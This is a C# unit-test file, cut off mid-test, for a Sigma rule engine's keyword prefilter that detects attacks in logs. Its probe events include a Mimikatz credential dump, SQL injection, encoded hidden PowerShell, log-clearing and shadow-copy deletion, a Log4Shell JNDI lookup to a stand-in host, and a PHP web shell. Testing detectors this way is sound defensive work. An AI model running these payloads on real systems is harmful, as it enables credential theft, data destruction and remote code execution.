// Copyright (c) 2026 TUM Trust Security. All rights reserved.
// Copyright (c) 2026 Pasit Boonpanase and Patchanon Wongtangton. All rights reserved.
// Licensed under the GNU Affero General Public License v3.0 (AGPL-3.0-or-later). See LICENSE in the project root for license information.

using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using System.Text;
using System.Threading;
using System.Threading.Tasks;
using Tum.Log.Infrastructure.Text;
using Tum.Trust.Security.Core.Models.Logging;
using Tum.Trust.Security.Core.Models.Sigma;
using Tum.Trust.Security.Infrastructure.Sigma;
using Xunit;

namespace Tum.Log.Tests;

public sealed class SigmaKeywordPrefilterTests
{
    private struct CollectingVisitor : IAhoCorasickVisitor<int>
    {
        public List<int> Hits;

        public void OnOutput(ReadOnlySpan<int> outputs)
        {
            for (int i = 0; i < outputs.Length; i++)
            {
                Hits.Add(outputs[i]);
            }
        }
    }

    [Fact]
    public void FoldOrdinalIgnoreCase_ExhaustiveBmpProof_SoundAndIdempotent()
    {
        // Group all 63,488 non-surrogate BMP characters into StringComparer.OrdinalIgnoreCase equivalence classes.
        var classes = new Dictionary<string, List<char>>(StringComparer.OrdinalIgnoreCase);

        for (int code = 0; code <= 0xFFFF; code++)
        {
            char c = (char)code;
            if (char.IsSurrogate(c))
            {
                continue;
            }

            char folded = AhoCorasickAutomaton<int>.FoldOrdinalIgnoreCase(c);
            char refolded = AhoCorasickAutomaton<int>.FoldOrdinalIgnoreCase(folded);
            Assert.Equal(folded, refolded);

            string s = c.ToString();
            if (!classes.TryGetValue(s, out var list))
            {
                list = new List<char>(2);
                classes[s] = list;
            }

            list.Add(c);
        }

        // Every pair of BMP characters that compare equal under OrdinalIgnoreCase MUST fold to the exact same char.
        foreach (var members in classes.Values)
        {
            if (members.Count <= 1)
            {
                continue;
            }

            char expected = AhoCorasickAutomaton<int>.FoldOrdinalIgnoreCase(members[0]);
            for (int i = 1; i < members.Count; i++)
            {
                char actual = AhoCorasickAutomaton<int>.FoldOrdinalIgnoreCase(members[i]);
                Assert.Equal(expected, actual);
            }
        }
    }

    [Fact]
    public void AhoCorasickAutomaton_OverlappingPatterns_Unicode_AndHighFanout_MatchAccurately()
    {
        var builder = new AhoCorasickAutomaton<int>.Builder(ignoreCase: true);
        builder.Add("he", 1);
        builder.Add("she", 2);
        builder.Add("his", 3);
        builder.Add("hers", 4);
        builder.Add("a", 10);
        builder.Add("ba", 11);
        builder.Add("cba", 12);
        builder.Add("dcba", 13);
        builder.Add("สวัสดี", 20);
        builder.Add("Σίγμα", 21);

        // Add >10 distinct branches from state "x" to exercise binary-search edge lookup (>8 edges).
        for (int i = 0; i < 16; i++)
        {
            builder.Add("x" + (char)('a' + i), 100 + i);
        }

        var automaton = builder.Build();
        Assert.False(automaton.IsEmpty);
        Assert.True(automaton.OutputNodeCount >= 26);

        var visited = new uint[automaton.OutputNodeCount];
        var visitor = new CollectingVisitor { Hits = new List<int>() };
        automaton.Scan("uSHErS DCBA สวัสดี ςίγμα Xm xP".AsSpan(), visited, generation: 1, ref visitor);

        var hitSet = visitor.Hits.ToHashSet();
        Assert.Contains(1, hitSet);   // he
        Assert.Contains(2, hitSet);   // she
        Assert.Contains(4, hitSet);   // hers
        Assert.DoesNotContain(3, hitSet); // his
        Assert.Contains(10, hitSet);  // a
        Assert.Contains(11, hitSet);  // ba
        Assert.Contains(12, hitSet);  // cba
        Assert.Contains(13, hitSet);  // dcba
        Assert.Contains(20, hitSet);  // Thai
        Assert.Contains(21, hitSet);  // Greek with final sigma ς -> σ
        Assert.Contains(112, hitSet); // xm
        Assert.Contains(115, hitSet); // xp
        Assert.DoesNotContain(100, hitSet); // xa

        // Scanning again with the same generation deduplicates already-visited output states.
        int countBefore = visitor.Hits.Count;
        automaton.Scan("ushers".AsSpan(), visited, generation: 1, ref visitor);
        Assert.Equal(countBefore, visitor.Hits.Count);

        // New generation reports hits again.
        visitor.Hits.Clear();
        automaton.Scan("HIS".AsSpan(), visited, generation: 2, ref visitor);
        Assert.Contains(3, visitor.Hits);
    }

    [Fact]
    public void PrefilterExtraction_ClassifiesIndexedVsKeywordlessRulesSoundly()
    {
        var engine = new SigmaRuleEngine(new SigmaEngineOptions
        {
            Mode = SigmaEvaluationMode.Indexed,
            HybridLinearThreshold = 0,
            EnableKeywordPrefilter = true
        });

        // 1. Indexed: AND-ed contains + exact
        engine.RegisterRule(new SigmaRule
        {
            Id = "idx-and",
            Title = "AND contains and exact",
            Selections = new()
            {
                ["sel1"] = new() { ["PayloadSanitized|contains"] = new() { "mimikatz" } },
                ["sel2"] = new() { ["EventName"] = new() { "PROC.EXEC" } }
            },
            Condition = "sel1 and sel2"
        });

        // 2. Indexed: sel and not filter (positive literal from sel)
        engine.RegisterRule(new SigmaRule
        {
            Id = "idx-and-not",
            Title = "AND NOT filter",
            Selections = new()
            {
                ["sel"] = new() { ["RequestPath|startswith"] = new() { "/api/admin" } },
                ["filter"] = new() { ["UserId"] = new() { "svc-health" } }
            },
            Condition = "sel and not filter"
        });

        // 3. Indexed: OR where BOTH branches have required literals
        engine.RegisterRule(new SigmaRule
        {
            Id = "idx-or-both",
            Title = "OR both literals",
            Selections = new()
            {
                ["sel1"] = new() { ["PayloadSanitized|endswith"] = new() { ".ps1" } },
                ["sel2"] = new() { ["Image|endswith"] = new() { "powershell.exe" } }
            },
            Condition = "sel1 or sel2"
        });

        // 4. Keywordless: pure NOT condition
        engine.RegisterRule(new SigmaRule
        {
            Id = "kwless-not",
            Title = "Pure NOT",
            Selections = new()
            {
                ["filter"] = new() { ["UserId"] = new() { "trusted" } }
            },
            Condition = "not filter"
        });

        // 5. Keywordless: OR with NOT branch
        engine.RegisterRule(new SigmaRule
        {
            Id = "kwless-or-not",
            Title = "OR with NOT",
            Selections = new()
            {
                ["sel"] = new() { ["PayloadSanitized|contains"] = new() { "rare_marker" } },
                ["filter"] = new() { ["Environment"] = new() { "Staging" } }
            },
            Condition = "sel or not filter"
        });

        // 6. Keywordless: regex-only rule
        engine.RegisterRule(new SigmaRule
        {
            Id = "kwless-regex",
            Title = "Regex only",
            Selections = new()
            {
                ["sel"] = new() { ["PayloadSanitized|re"] = new() { @"user_[0-9]{4}" } }
            },
            Condition = "sel"
        });

        // 7. Keywordless: CIDR-only rule
        engine.RegisterRule(new SigmaRule
        {
            Id = "kwless-cidr",
            Title = "CIDR only",
            Selections = new()
            {
                ["sel"] = new() { ["ClientIp|cidr"] = new() { "198.51.100.0/24" } }
            },
            Condition = "sel"
        });

        // 8. Keywordless: numeric StatusCode only
        engine.RegisterRule(new SigmaRule
        {
            Id = "kwless-status",
            Title = "Numeric status only",
            Selections = new()
            {
                ["sel"] = new() { ["StatusCode"] = new() { "418" } }
            },
            Condition = "sel"
        });

        // 9. Keywordless: surrogate-pair emoji literal (UTF-16 surrogate falls back safely)
        engine.RegisterRule(new SigmaRule
        {
            Id = "kwless-surrogate",
            Title = "Surrogate emoji",
            Selections = new()
            {
                ["sel"] = new() { ["PayloadSanitized|contains"] = new() { "\U0001F525alert" } }
            },
            Condition = "sel"
        });

        // 10. Keywordless: empty string literal
        engine.RegisterRule(new SigmaRule
        {
            Id = "kwless-empty",
            Title = "Empty string exact",
            Selections = new()
            {
                ["sel"] = new() { ["UserId"] = new() { "" } }
            },
            Condition = "sel"
        });

        var stats = engine.GetKeywordPrefilterStats();
        Assert.Equal(10, stats.TotalRules);
        Assert.Equal(3, stats.IndexedRules);
        Assert.Equal(7, stats.KeywordlessRules);
        Assert.True(stats.PatternCount >= 4);

        var entry = new TumLogEntry
        {
            EventName = "PROC.EXEC",
            PayloadSanitized = "run MIMIKATZ user_9999 \U0001F525alert",
            RequestPath = "/API/ADMIN/users",
            ClientIp = "198.51.100.42",
            StatusCode = 418,
            UserId = "",
            Environment = "Production",
            Attributes = new Dictionary<string, string> { [TumLogAttributes.Image] = @"C:\Windows\POWERSHELL.EXE" }
        };

        var linear = engine.EvaluateLinear(entry).Select(m => m.RuleId).ToList();
        var indexed = engine.Evaluate(entry).Select(m => m.RuleId).ToList();
        Assert.Equal(10, linear.Count);
        Assert.Equal(linear, indexed);
    }

    [Fact]
    public void Prefilter_EvasionNormalization_AndModifiers_MatchLinearExactly()
    {
        var engine = new SigmaRuleEngine(new SigmaEngineOptions
        {
            Mode = SigmaEvaluationMode.Indexed,
            HybridLinearThreshold = 0,
            EnableKeywordPrefilter = true
        });

        engine.RegisterRules(new[]
        {
            new SigmaRule
            {
                Id = "evasion-sqli",
                Title = "Evasion SQLi",
                Selections = new()
                {
                    ["sel"] = new() { ["PayloadSanitized|contains"] = new() { "union select" } }
                },
                Condition = "sel"
            },
            new SigmaRule
            {
                Id = "mod-base64offset",
                Title = "Base64 offset",
                Selections = new()
                {
                    ["sel"] = new() { ["PayloadSanitized|base64offset|contains"] = new() { "Invoke-Mimikatz" } }
                },
                Condition = "sel"
            },
            new SigmaRule
            {
                Id = "mod-windash-all",
                Title = "Windash all",
                Selections = new()
                {
                    ["sel"] = new() { ["PayloadSanitized|windash|contains|all"] = new() { "-nop", "-enc" } }
                },
                Condition = "sel"
            },
            new SigmaRule
            {
                Id = "unicode-greek-kelvin",
                Title = "Unicode case",
                Selections = new()
                {
                    ["sel"] = new() { ["PayloadSanitized|contains"] = new() { "ΚΕΛΒΙΝ", "ΣΙΓΜΑ" } }
                },
                Condition = "sel"
            }
        });

        Assert.Equal(4, engine.GetKeywordPrefilterStats().IndexedRules);

        string offset1B64 = Convert.ToBase64String(Encoding.UTF8.GetBytes("XInvoke-Mimikatz"));
        var probes = new[]
        {
            new TumLogEntry { PayloadSanitized = "id=1%20UnIoN/**/s\u0435l\u0435ct%201" },          // URL + SQL comment + Cyrillic е
            new TumLogEntry { PayloadSanitized = "id=1 \uFF35\uFF2E\uFF29\uFF2F\uFF2E \u200Bselect" }, // Fullwidth + zero-width
            new TumLogEntry { PayloadSanitized = "powershell -e " + offset1B64 },                     // base64offset
            new TumLogEntry { PayloadSanitized = "powershell /NOP —ENC AAAA" },                       // windash slash + em-dash
            new TumLogEntry { PayloadSanitized = "probe ςιγμα test" },                                // Greek final sigma
            new TumLogEntry { PayloadSanitized = "benign normal request" }
        };

        foreach (var probe in probes)
        {
            var expected = engine.EvaluateLinear(probe).Select(m => m.RuleId).ToList();
            var actual = engine.Evaluate(probe).Select(m => m.RuleId).ToList();
            Assert.Equal(expected, actual);
        }

        Assert.Single(engine.Evaluate(probes[0]));
        Assert.Single(engine.Evaluate(probes[1]));
        Assert.Single(engine.Evaluate(probes[2]));
        Assert.Single(engine.Evaluate(probes[3]));
        Assert.Single(engine.Evaluate(probes[4]));
        Assert.Empty(engine.Evaluate(probes[5]));
    }

    [Fact]
    public async Task OptionToggle_SnapshotRebuild_RemoveClear_AndConcurrentReads_AreAtomicAndConsistent()
    {
        var defaultOpts = new SigmaEngineOptions();
        Assert.True(defaultOpts.EnableKeywordPrefilter);

        var disabledEngine = new SigmaRuleEngine(new SigmaEngineOptions
        {
            Mode = SigmaEvaluationMode.Indexed,
            HybridLinearThreshold = 0,
            EnableKeywordPrefilter = false
        });
        disabledEngine.RegisterRule(new SigmaRule
        {
            Id = "r1",
            Title = "R1",
            Selections = new() { ["sel"] = new() { ["PayloadSanitized|contains"] = new() { "alpha_token" } } },
            Condition = "sel"
        });
        Assert.Equal(0, disabledEngine.GetKeywordPrefilterStats().IndexedRules);
        Assert.Equal(0, disabledEngine.GetKeywordPrefilterStats().PatternCount);
        Assert.Single(disabledEngine.Evaluate(new TumLogEntry { PayloadSanitized = "hit alpha_token" }));

        // Toggle on atomically
        disabledEngine.SetKeywordPrefilterEnabled(true);
        Assert.Equal(1, disabledEngine.GetKeywordPrefilterStats().IndexedRules);
        Assert.Single(disabledEngine.Evaluate(new TumLogEntry { PayloadSanitized = "hit alpha_token" }));

        // Disable rule -> suppressed even when pre-filter hits
        Assert.True(disabledEngine.SetRuleEnabled("r1", false));
        Assert.Empty(disabledEngine.Evaluate(new TumLogEntry { PayloadSanitized = "hit alpha_token" }));
        Assert.True(disabledEngine.SetRuleEnabled("r1", true));

        // UpdateLogsourceRouting preserves prefilter and updates routing atomically
        disabledEngine.RegisterRule(new SigmaRule
        {
            Id = "r2-k8s",
            Title = "K8s Rule",
            LogSource = new SigmaLogSource { Product = "k8s" },
            Selections = new() { ["sel"] = new() { ["PayloadSanitized|contains"] = new() { "kube_secret" } } },
            Condition = "sel"
        });
        disabledEngine.UpdateLogsourceRouting(SigmaLogsourceRoutingConfig.Create(
            new Dictionary<string, string> { ["k8s"] = "kubernetes" },
            Array.Empty<string>(),
            disabledEngine.GetLogsourceRoutingLimits()));

        Assert.Equal(2, disabledEngine.GetKeywordPrefilterStats().IndexedRules);
        var k8sEntry = new TumLogEntry
        {
            PayloadSanitized = "read kube_secret",
            Attributes = new Dictionary<string, string> { [TumLogAttributes.LogSourceProduct] = "kubernetes" }
        };
        Assert.Equal(new[] { "r2-k8s" }, disabledEngine.Evaluate(k8sEntry).Select(m => m.RuleId).ToArray());

        // Concurrent readers during atomic rebuilds (register/remove/toggle) never throw or corrupt state.
        using var cts = new CancellationTokenSource();
        var readerErrors = new List<Exception>();
        var readers = Enumerable.Range(0, 4).Select(workerId => Task.Run(() =>
        {
            _ = workerId;
            var probe = new TumLogEntry { PayloadSanitized = "hit alpha_token read kube_secret" };
            while (!cts.IsCancellationRequested)
            {
                try
                {
                    disabledEngine.Evaluate(probe);
                }
                catch (Exception ex)
                {
                    lock (readerErrors) readerErrors.Add(ex);
                }
            }
        })).ToArray();

        for (int i = 0; i < 40; i++)
        {
            disabledEngine.RegisterRule(new SigmaRule
            {
                Id = $"churn-{i}",
                Title = $"Churn {i}",
                Selections = new() { ["sel"] = new() { ["PayloadSanitized|contains"] = new() { $"tok_{i}" } } },
                Condition = "sel"
            });
            if (i % 5 == 0)
            {
                disabledEngine.SetKeywordPrefilterEnabled((i & 1) == 0);
            }
            if (i > 0)
            {
                disabledEngine.RemoveRule($"churn-{i - 1}");
            }
        }

        cts.Cancel();
        await Task.WhenAll(readers);
        Assert.Empty(readerErrors);

        disabledEngine.ClearRules();
        Assert.Equal(0, disabledEngine.GetKeywordPrefilterStats().TotalRules);
        Assert.Equal(0, disabledEngine.GetKeywordPrefilterStats().PatternCount);
    }

    [Fact]
    public void BuiltInRepositoryRules_PrefilteredHybridAndIndexed_MatchLinearExactly()
    {
        string rulesDir = Path.GetFullPath(Path.Combine(AppContext.BaseDirectory, "..", "..", "..", "..", "..", "rules"));
        if (!Directory.Exists(rulesDir))
        {
            rulesDir = Path.GetFullPath(Path.Combine(Directory.GetCurrentDirectory(), "rules"));
        }

        var rules = new List<SigmaRule>();
        foreach (string file in Directory.EnumerateFiles(rulesDir, "*.yml", SearchOption.AllDirectories))
        {
            foreach (var rule in SigmaRuleParser.ParseYamlDocuments(File.ReadAllText(file)))
            {
                if (rule.Correlation == null)
                {
                    rules.Add(rule);
                }
            }
        }

        Assert.NotEmpty(rules);

        var prefilterEngine = new SigmaRuleEngine(new SigmaEngineOptions
        {
            Mode = SigmaEvaluationMode.Hybrid,
            HybridLinearThreshold = 0,
            EnableKeywordPrefilter = true
        });
        prefilterEngine.RegisterRules(rules);

        var stats = prefilterEngine.GetKeywordPrefilterStats();
        Assert.Equal(rules.Count, stats.TotalRules);
        Assert.True(stats.IndexedRules > 0, "Expected built-in Sigma rules to yield indexed keyword clauses.");

        var probes = new[]
        {
            new TumLogEntry { EventName = "PROC.EXEC", PayloadSanitized = "MIMIKATZ # SEKURLSA::LOGONPASSWORDS" },
            new TumLogEntry { EventName = "HTTP.REQUEST", RequestPath = "/api/v1/users?id=1%20UNION/**/SELECT%20password%20FROM%20users--", PayloadSanitized = "GET /api/v1/users?id=1 UNION SELECT password FROM users--" },
            new TumLogEntry { EventName = "PROC.EXEC", PayloadSanitized = "powershell.exe -nop -w hidden -enc JABjAGwAaQBlAG4AdAA=" },
            new TumLogEntry { EventName = "PROC.EXEC", PayloadSanitized = "wevtutil cl Security && vssadmin delete shadows /all /quiet" },
            new TumLogEntry { EventName = "APP.ERROR", PayloadSanitized = "javax.naming.InitialContext ${jndi:ldap://evil.test/a}" },
            new TumLogEntry { EventName = "FIM.WRITE", RequestPath = "/var/www/html/uploads/shell.php.jpg", PayloadSanitized = "<?php system($_GET['c']); ?>" },
            new TumLogEntry { EventName = "HTTP.REQUEST", RequestPath = "/healthz", HttpMethod = "GET", StatusCode = 200, PayloadSanitized = "OK" }
        };

        foreach (var probe in probes)
        {
            var linear = prefilterEngine.EvaluateLinear(probe).Select(m => m.RuleId).ToList();
            var hybrid = prefilterEngine.Evaluate(probe).Select(m => m.RuleId).ToList();
            var indexed = prefilterEngine.EvaluateIndexed(probe).Select(m => m.RuleId).ToList();
            Assert.Equal(linear, hybrid);
            Assert.Equal(linear, indexed);
        }
    }

    [Fact]
    public void FuzzEquivalence_250GeneratedRules_600GeneratedEvents_ZeroMissedOrExtraDetections()
    {
        var rng = new Random(20261210);

        string[] vocab =
        [
            "alpha", "bravo", "charlie", "delta", "echo", "foxtrot", "golf", "hotel",
            "mimikatz", "powershell", "cmd.exe", "bash", "/api/v1/admin", "/etc/passwd",
            "union select", "script", "jndi:ldap", "wevtutil", "vssadmin", "certutil",
            "whoami", "net user", "Invoke-Expression", "-nop", "-enc",
            "Σίγμα", "Кельвин", "สวัสดี", "İzmir", "\u212Aelvin", "\U0001F525fire", ""
        ];

        string[] stringFields =
        [
            "EventName", "PayloadSanitized", "ClientIp", "RequestPath", "HttpMethod",
            "UserId", "Severity", "StandardAction", "ApplicationName", "Environment",
            "ParentImage", "Image", "DestinationIp", "DestinationPort", "BytesReceived",
            "Hostname", "ProcessId"
        ];

        string[] products = ["", "tumlog", "windows", "linux", "webserver", "network", "k8s"];
        string[] categories = ["", "process_creation", "webserver", "firewall", "authentication"];

        var rules = new List<SigmaRule>(250);
        for (int i = 0; i < 250; i++)
        {
            rules.Add(GenerateRandomRule(rng, i, vocab, stringFields, products, categories));
        }

        var routingAliases = new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase)
        {
            ["k8s"] = "kubernetes"
        };

        var prefilterEngine = new SigmaRuleEngine(new SigmaEngineOptions
        {
            Mode = SigmaEvaluationMode.Hybrid,
            HybridLinearThreshold = 0,
            EnableKeywordPrefilter = true,
            LogsourceAliases = new Dictionary<string, string>(routingAliases, StringComparer.OrdinalIgnoreCase)
        });
        prefilterEngine.RegisterRules(rules);

        var hybridNoPrefilterEngine = new SigmaRuleEngine(new SigmaEngineOptions
        {
            Mode = SigmaEvaluationMode.Hybrid,
            HybridLinearThreshold = 0,
            EnableKeywordPrefilter = false,
            LogsourceAliases = new Dictionary<string, string>(routingAliases, StringComparer.OrdinalIgnoreCase)
        });
        hybridNoPrefilterEngine.RegisterRules(rules);

        var stats = prefilterEngine.GetKeywordPrefilterStats();
        Assert.Equal(250, stats.TotalRules);
        Assert.True(stats.IndexedRules > 100, $"Expected >100 indexed rules, got {stats.IndexedRules}");
        Assert.True(stats.KeywordlessRules > 10, $"Expected >10 keywordless rules, got {stats.KeywordlessRules}");

        int totalLinearMatches = 0;
        int totalTaggedMatches = 0;

        for (int e = 0; e < 600; e++)
        {
            bool tagged = e >= 300;
            var entry = GenerateRandomEvent(rng, e, vocab, tagged);

            if (!tagged)
            {
                // Untagged events: Linear, Hybrid+Prefilter, Indexed+Prefilter, Hybrid-NoPrefilter MUST all be 100% identical in exact order.
                var linear = prefilterEngine.EvaluateLinear(entry).Select(m => m.RuleId).ToList();
                var hybridPrefilter = prefilterEngine.Evaluate(entry).Select(m => m.RuleId).ToList();
                var indexedPrefilter = prefilterEngine.EvaluateIndexed(entry).Select(m => m.RuleId).ToList();
                var hybridNoPrefilter = hybridNoPrefilterEngine.Evaluate(entry).Select(m => m.RuleId).ToList();

                totalLinearMatches += linear.Count;
                Assert.Equal(linear, hybridPrefilter);
                Assert.Equal(linear, indexedPrefilter);
                Assert.Equal(linear, hybridNoPrefilter);
            }
            else
            {
                // Tagged events: Hybrid+Prefilter MUST match the exact same rule set as Hybrid-NoPrefilter
                // (SigmaLogsourceIndex.GetCandidates orders GlobalBucket ahead of ScopedRules, while
                // prefilter preserves exact registration order).
                var hybridNoPrefilter = hybridNoPrefilterEngine.Evaluate(entry).Select(m => m.RuleId).OrderBy(x => x, StringComparer.Ordinal).ToList();
                var hybridPrefilter = prefilterEngine.Evaluate(entry).Select(m => m.RuleId).OrderBy(x => x, StringComparer.Ordinal).ToList();
                var indexedPrefilter = prefilterEngine.EvaluateIndexed(entry).Select(m => m.RuleId).OrderBy(x => x, StringComparer.Ordinal).ToList();

                totalTaggedMatches += hybridNoPrefilter.Count;
                Assert.Equal(hybridNoPrefilter, hybridPrefilter);
                Assert.Equal(hybridNoPrefilter, indexedPrefilter);
            }
        }

        // Ensure the fuzz corpus actually triggered substantial matches (not vacuously all-empty).
        Assert.True(totalLinearMatches > 100, $"Expected >100 untagged fuzz matches, got {totalLinearMatches}");
        Assert.True(totalTaggedMatches > 100, $"Expected >100 tagged fuzz matches, got {totalTaggedMatches}");
    }

    private static SigmaRule GenerateRandomRule(
        Random rng,
        int id,
        string[] vocab,
        string[] stringFields,
        string[] products,
        string[] categories)
    {
        int shape = rng.Next(0, 8);
        var selections = new Dictionary<string, Dictionary<string, List<string>>>();

        Dictionary<string, List<string>> MakeSelector(bool allowRegexOrCidr)
        {
            var dict = new Dictionary<string, List<string>>();
            int predCount = rng.Next(1, 3);
            for (int p = 0; p < predCount; p++)
            {
                int kind = allowRegexOrCidr ? rng.Next(0, 10) : rng.Next(0, 7);
                string field = stringFields[rng.Next(stringFields.Length)];
                switch (kind)
                {
                    case 0: // exact
                        dict.TryAdd(field, [vocab[rng.Next(vocab.Length)]]);
                        break;
                    case 1: // contains single
                        dict.TryAdd(field + "|contains", [vocab[rng.Next(vocab.Length)]]);
                        break;
                    case 2: // contains OR list
                        dict.TryAdd(field + "|contains", [vocab[rng.Next(vocab.Length)], vocab[rng.Next(vocab.Length)]]);
                        break;
                    case 3: // contains|all
                        dict.TryAdd(field + "|contains|all", [vocab[rng.Next(vocab.Length)], vocab[rng.Next(vocab.Length)]]);
                        break;
                    case 4: // startswith
                        dict.TryAdd(field + "|startswith", [vocab[rng.Next(vocab.Length)]]);
                        break;
                    case 5: // endswith
                        dict.TryAdd(field + "|endswith", [vocab[rng.Next(vocab.Length)]]);
                        break;
                    case 6: // windash or base64offset
                        if (rng.Next(2) == 0)
                        {
                            dict.TryAdd("PayloadSanitized|windash|contains", [rng.Next(2) == 0 ? "-nop" : "-enc"]);
                        }
                        else
                        {
                            dict.TryAdd("PayloadSanitized|base64offset|contains", ["mimikatz"]);
                        }
                        break;
                    case 7: // regex
                        dict.TryAdd("PayloadSanitized|re", [@"(alpha|delta)_[0-9]+"]);
                        break;
                    case 8: // cidr
                        dict.TryAdd("ClientIp|cidr", [rng.Next(2) == 0 ? "10.0.0.0/8" : "192.168.1.0/24"]);
                        break;
                    default: // StatusCode int?
                        dict.TryAdd("StatusCode", [rng.Next(2) == 0 ? "200" : "500"]);
                        break;
                }
            }

            return dict;
        }

        string condition;
        switch (shape)
        {
            case 0:
            case 1:
                selections["sel1"] = MakeSelector(allowRegexOrCidr: true);
                condition = "sel1";
                break;
            case 2:
                selections["sel1"] = MakeSelector(allowRegexOrCidr: false);
                selections["sel2"] = MakeSelector(allowRegexOrCidr: true);
                condition = "sel1 and sel2";
                break;
            case 3:
                selections["sel1"] = MakeSelector(allowRegexOrCidr: false);
                selections["sel2"] = MakeSelector(allowRegexOrCidr: true);
                condition = "sel1 or sel2";
                break;
            case 4:
                selections["sel1"] = MakeSelector(allowRegexOrCidr: false);
                selections["filter"] = MakeSelector(allowRegexOrCidr: true);
                condition = "sel1 and not filter";
                break;
            case 5:
                selections["filter"] = MakeSelector(allowRegexOrCidr: true);
                condition = "not filter";
                break;
            case 6:
                selections["sel1"] = MakeSelector(allowRegexOrCidr: false);
                selections["filter"] = MakeSelector(allowRegexOrCidr: false);
                condition = "sel1 or not filter";
                break;
            default:
                selections["sel1"] = MakeSelector(allowRegexOrCidr: false);
                selections["sel2"] = MakeSelector(allowRegexOrCidr: true);
                selections["sel3"] = MakeSelector(allowRegexOrCidr: false);
                condition = "(sel1 or sel2) and sel3";
                break;
        }

        string prod = products[rng.Next(products.Length)];
        string cat = categories[rng.Next(categories.Length)];

        return new SigmaRule
        {
            Id = $"fuzz-{id:D4}",
            Title = $"Fuzz Rule {id}",
            LogSource = new SigmaLogSource
            {
                Product = string.IsNullOrEmpty(prod) ? null : prod,
                Category = string.IsNullOrEmpty(cat) ? null : cat
            },
            Selections = selections,
            Condition = condition
        };
    }

    private static TumLogEntry GenerateRandomEvent(Random rng, int idx, string[] vocab, bool tagged)
    {
        string? MaybeField(int nullChancePercent = 25)
        {
            int roll = rng.Next(100);
            if (roll < nullChancePercent) return null;
            if (roll < nullChancePercent + 5) return "";

            string a = vocab[rng.Next(vocab.Length)];
            string b = vocab[rng.Next(vocab.Length)];

            // Randomly vary case, evasion encodings, and regex-matching numbers.
            int style = rng.Next(7);
            return style switch
            {
                0 => a,
                1 => a.ToUpperInvariant(),
                2 => $"{a} {b} alpha_{rng.Next(100)}",
                3 => $"{a.Replace(" ", "%20")}/*comment*/{b}",
                4 => $"{a} {Convert.ToBase64String(Encoding.UTF8.GetBytes("X" + a))}",
                5 => $"{a.Replace('-', '/')} {b.Replace('e', '\u0435')}",
                _ => $"{a}\u200B{b}"
            };
        }

        var attrs = new Dictionary<string, string>();
        void MaybeAttr(string key)
        {
            string? val = MaybeField(40);
            if (val != null) attrs[key] = val;
        }

        MaybeAttr(TumLogAttributes.ParentImage);
        MaybeAttr(TumLogAttributes.Image);
        MaybeAttr(TumLogAttributes.DestinationIp);
        MaybeAttr(TumLogAttributes.DestinationPort);
        MaybeAttr(TumLogAttributes.BytesReceived);
        MaybeAttr(TumLogAttributes.Hostname);
        MaybeAttr(TumLogAttributes.ProcessId);

        if (tagged)
        {
            string[] entryProds = ["windows", "linux", "webserver", "network", "kubernetes", "tumlog"];
            string[] entryCats = ["process_creation", "webserver", "firewall", "authentication"];
            attrs[TumLogAttributes.LogSourceProduct] = entryProds[rng.Next(entryProds.Length)];
            if (rng.Next(2) == 0)
            {
                attrs[TumLogAttributes.LogSourceCategory] = entryCats[rng.Next(entryCats.Length)];
            }
        }

        string? clientIp = rng.Next(4) switch
        {
            0 => "10.20.30.40",
            1 => "192.168.1.55",
            2 => "::ffff:10.0.0.7",
            _ => MaybeField(30)
        };

        return new TumLogEntry
        {
            LogId = $"fuzz-evt-{idx}",
            EventName = MaybeField(20) ?? string.Empty,
            PayloadSanitized = MaybeField(15) ?? string.Empty,
            ClientIp = clientIp!,
            RequestPath = MaybeField(30),
            HttpMethod = MaybeField(30),
            StatusCode = rng.Next(4) switch { 0 => 200, 1 => 500, 2 => 404, _ => null },
            UserId = MaybeField(30),
            Severity = MaybeField(30) ?? "Information",
            StandardAction = MaybeField(30) ?? "ACTION",
            ApplicationName = MaybeField(30) ?? "app",
            Environment = MaybeField(30) ?? "Production",
            Attributes = attrs.Count > 0 ? attrs : null
        };
    }

    private static SigmaRule KeywordRule(string id, string keyword) => SigmaRuleParser.ParseYaml($"""
        title: Prefilter {id}
        id: {id}
        status: stable
        description: Prefilter catalog consistency rule.
        level: medium
        logsource:
          product: tumlog
        detection:
          selection:
            PayloadSanitized|contains: '{keyword}'
          condition: selection
        """);

    private static TumLogEntry Probe(string payload) => new() { EventName = "PROC.EXEC", PayloadSanitized = payload };

    private static void AssertPrefilteredMatchesLinear(SigmaRuleEngine engine, params string[] payloads)
    {
        foreach (string payload in payloads)
        {
            var entry = Probe(payload);
            var linear = engine.EvaluateLinear(entry).Select(m => m.RuleId).ToList();
            Assert.Equal(linear, engine.Evaluate(entry).Select(m => m.RuleId).ToList());
            Assert.Equal(linear, engine.EvaluateIndexed(entry).Select(m => m.RuleId).ToList());
        }
    }

    [Fact]
    public void Prefilter_StaysConsistentAcrossReplaceRestoreAndIncrementalChanges()
    {
        var engine = new SigmaRuleEngine(new SigmaEngineOptions
        {
            Mode = SigmaEvaluationMode.Hybrid,
            HybridLinearThreshold = 0,
            EnableKeywordPrefilter = true
        });

        engine.ReplaceRules([KeywordRule("pf-a", "kw-alpha")]);
        Assert.Equal(["pf-a"], engine.Evaluate(Probe("x KW-ALPHA y")).Select(m => m.RuleId));
        Assert.Empty(engine.Evaluate(Probe("kw-beta")));

        object? state = engine.CaptureCatalogState();
        Assert.NotNull(state);

        // Replace with a disjoint catalog of the same size: a stale automaton would still only know "kw-alpha".
        engine.ReplaceRules([KeywordRule("pf-b", "kw-beta")]);
        Assert.Empty(engine.Evaluate(Probe("kw-alpha")));
        Assert.Equal(["pf-b"], engine.Evaluate(Probe("kw-beta")).Select(m => m.RuleId));
        Assert.Equal(1, engine.GetKeywordPrefilterStats().IndexedRules);

        // Restoring the captured catalog must restore its pre-filter too.
        engine.RestoreCatalogState(state!);
        Assert.Equal(["pf-a"], engine.Evaluate(Probe("kw-alpha")).Select(m => m.RuleId));
        Assert.Empty(engine.Evaluate(Probe("kw-beta")));
        AssertPrefilteredMatchesLinear(engine, "kw-alpha", "kw-beta", "none");

        // Incremental register, disable, enable and remove each republish a consistent snapshot.
        engine.RegisterRule(KeywordRule("pf-c", "kw-gamma"));
        Assert.Equal(["pf-c"], engine.Evaluate(Probe("kw-gamma")).Select(m => m.RuleId));
        Assert.Equal(2, engine.GetKeywordPrefilterStats().IndexedRules);

        Assert.True(engine.SetRuleEnabled("pf-a", false));
        Assert.Empty(engine.Evaluate(Probe("kw-alpha")));
        Assert.True(engine.SetRuleEnabled("pf-a", true));
